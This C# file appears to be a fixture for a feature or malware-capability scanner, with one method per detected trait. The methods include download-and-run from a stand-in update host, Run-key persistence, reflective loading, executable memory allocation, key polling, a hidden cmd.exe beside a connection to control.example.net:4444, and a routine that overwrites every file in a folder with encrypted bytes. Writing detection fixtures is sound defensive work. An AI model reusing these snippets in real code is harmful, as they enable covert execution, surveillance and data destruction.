// A program with one method for each thing that the search for features finds.
using System;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Diagnostics;
using System.Linq;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Threading;
using Microsoft.Win32;

static class Native {
    [DllImport("kernel32")] public static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr s, uint t, uint p);
    [DllImport("user32.dll", EntryPoint = "GetAsyncKeyState")] public static extern short Key(int k);
}
class Hasher {
    static readonly uint[] K = { 0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5 };
    public uint Mix(byte[] p) { uint h = 7; for (int i = 0; i < p.Length; i++) h = (h << 5 | h >> 27) ^ (p[i] + K[i & 7]); return h; }
}
class Notes {
    readonly string path = "/etc/notes.conf";
    const string Unused = "http://unused.example.org/x";
    public string[] Load() { return File.ReadAllLines(path).Where(l => Regex.IsMatch(l, "^a+$")).ToArray(); }
    public void Save(string[] all) { using (var w = new StreamWriter(path)) foreach (var l in all) w.WriteLine(l); }
}
static class Program {
    static void Update() {
        var c = new WebClient();
        c.DownloadFile("http://updates.example.com/new.exe", "new.exe");
        Process.Start("new.exe", "/quiet");
    }
    static void Install() {
        using (var k = Registry.CurrentUser.OpenSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Run", true)) k.SetValue("me", "x.exe");
    }
    static object Hidden(byte[] b) { var a = Assembly.Load(b); return a.EntryPoint.Invoke(null, null); }
    static object Named() { return Assembly.Load("System.Xml"); }
    static IntPtr Room() { return Native.VirtualAlloc(IntPtr.Zero, (UIntPtr)100, 0x3000, 0x40); }
    static void Keys() { ThreadPool.QueueUserWorkItem(_ => { while (true) { if (Native.Key(13) != 0) Console.WriteLine("k"); Thread.Sleep(10); } }); }
    static void Talk() {
        var t = new TcpClient("control.example.net", 4444);
        var i = new ProcessStartInfo("cmd.exe") { RedirectStandardInput = true, UseShellExecute = false, WindowStyle = ProcessWindowStyle.Hidden };
        Process.Start(i); t.Close();
    }
    static bool Alone() { bool b; new Mutex(true, "Global\\only-me", out b); return b; }
    static void Lock(string d) {
        foreach (var f in Directory.GetFiles(d)) { using (var a = Aes.Create()) { var e = a.CreateEncryptor(); File.WriteAllBytes(f, e.TransformFinalBlock(new byte[4], 0, 4)); } }
    }
    static void Main(string[] a) { Update(); Install(); Hidden(null); Named(); Room(); Keys(); Talk(); Alone(); Lock("."); new Notes().Save(new Notes().Load()); Console.WriteLine(new Hasher().Mix(new byte[3])); }
}
